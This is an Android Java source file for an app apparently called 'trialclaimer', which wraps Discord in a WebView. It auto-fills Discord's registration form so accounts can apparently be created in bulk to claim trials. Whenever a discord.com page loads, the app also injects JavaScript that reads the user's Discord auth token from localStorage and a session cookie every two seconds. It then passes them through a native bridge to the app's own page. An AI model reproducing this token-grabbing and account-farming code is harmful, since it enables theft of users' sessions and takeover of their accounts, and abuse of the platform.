package com.he.trialclaimer;

import android.app.Activity;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.os.Bundle;
import android.webkit.JavascriptInterface;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;

public class MainActivity extends Activity {
    private WebView wv;
    private String pendingFill = null;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        wv = new WebView(this);
        WebSettings s = wv.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setAllowFileAccess(true);
        s.setDatabaseEnabled(true);
        s.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        s.setUserAgentString("Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36");

        wv.addJavascriptInterface(new Bridge(), "AndroidBridge");
        wv.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageFinished(WebView view, String url) {
                if (url != null && url.contains("discord.com/register") && pendingFill != null) {
                    view.evaluateJavascript(pendingFill, null);
                }
                if (url != null && url.contains("discord.com")) {
                    String grab = "(function(){" +
                        "function grab(){" +
                        "  try {" +
                        "    var t = localStorage.getItem('token');" +
                        "    if(t){ t = t.replace(/^\"|\"$/g,''); if(t && t.length > 20){ if(window.AndroidBridge) AndroidBridge.saveToken(t); } }" +
                        "    var tok = (document.cookie.match(/__Secure-authjs\.session-token=([^;]+)/)||[])[1];" +
                        "    if(tok && window.AndroidBridge) AndroidBridge.saveToken(tok);" +
                        "  } catch(e){}" +
                        "}" +
                        "grab(); setInterval(grab, 2000);" +
                        "})();";
                    view.evaluateJavascript(grab, null);
                }
            }
        });
        wv.setWebChromeClient(new WebChromeClient());
        wv.loadUrl("file:///android_asset/index.html");
        setContentView(wv);
    }

    @Override
    public void onBackPressed() {
        if (wv.canGoBack()) wv.goBack();
        else super.onBackPressed();
    }

    public class Bridge {
        @JavascriptInterface
        public void copyText(String text) {
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            cm.setPrimaryClip(ClipData.newPlainText("account", text));
        }

        @JavascriptInterface
        public void openUrl(final String url) {
            runOnUiThread(() -> wv.loadUrl(url));
        }

        @JavascriptInterface
        public void saveToken(final String token) {
            runOnUiThread(() -> {
                if (token != null && !token.isEmpty()) {
                    wv.evaluateJavascript("(function(){ if(typeof window.__onToken==='function') window.__onToken(" + jsStr(token) + "); })()", null);
                }
            });
        }

        @JavascriptInterface
        public void openHome() {
            runOnUiThread(() -> wv.loadUrl("file:///android_asset/index.html"));
        }

        @JavascriptInterface
        public void openDiscordFilled(final String email, final String display, final String username,
                                      final String password, final String day, final String month, final String year) {
            String js = "(function(){" +
                "function setVal(el,v){ if(!el) return; var setter=Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype,'value').set; setter.call(el,v); el.dispatchEvent(new Event('input',{bubbles:true})); el.dispatchEvent(new Event('change',{bubbles:true})); }" +
                "function fill(){ " +
                "  var inputs = document.querySelectorAll('input'); " +
                "  var emailEl = document.querySelector('input[name=\"email\"]') || document.querySelector('input[type=\"email\"]') || (inputs[0]||null);" +
                "  if(emailEl) setVal(emailEl, " + jsStr(email) + ");" +
                "  var dispEl = document.querySelector('input[name=\"global_name\"]') || document.querySelector('input[name=\"displayName\"]');" +
                "  if(!dispEl && inputs[1]) dispEl = inputs[1];" +
                "  if(dispEl) setVal(dispEl, " + jsStr(display) + ");" +
                "  var userEl = document.querySelector('input[name=\"username\"]');" +
                "  if(!userEl && inputs[2]) userEl = inputs[2];" +
                "  if(userEl) setVal(userEl, " + jsStr(username) + ");" +
                "  var passEl = document.querySelector('input[name=\"password\"]') || document.querySelector('input[type=\"password\"]');" +
                "  if(passEl) setVal(passEl, " + jsStr(password) + ");" +
                "  var selects = document.querySelectorAll('select');" +
                "  if(selects[0]) { selects[0].value = " + jsStr(day) + "; selects[0].dispatchEvent(new Event('change',{bubbles:true})); }" +
                "  if(selects[1]) { selects[1].value = " + jsStr(month) + "; selects[1].dispatchEvent(new Event('change',{bubbles:true})); }" +
                "  if(selects[2]) { selects[2].value = " + jsStr(year) + "; selects[2].dispatchEvent(new Event('change',{bubbles:true})); }" +
                "}" +
                "fill();" +
                "var tries=0; var t=setInterval(function(){ fill(); tries++; if(tries>15) clearInterval(t); }, 500);" +
                "})();";
            pendingFill = js;
            runOnUiThread(() -> wv.loadUrl("https://discord.com/register"));
        }
    }

    private String jsStr(String s) {
        if (s == null) s = "";
        return "\"" + s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n") + "\"";
    }
}
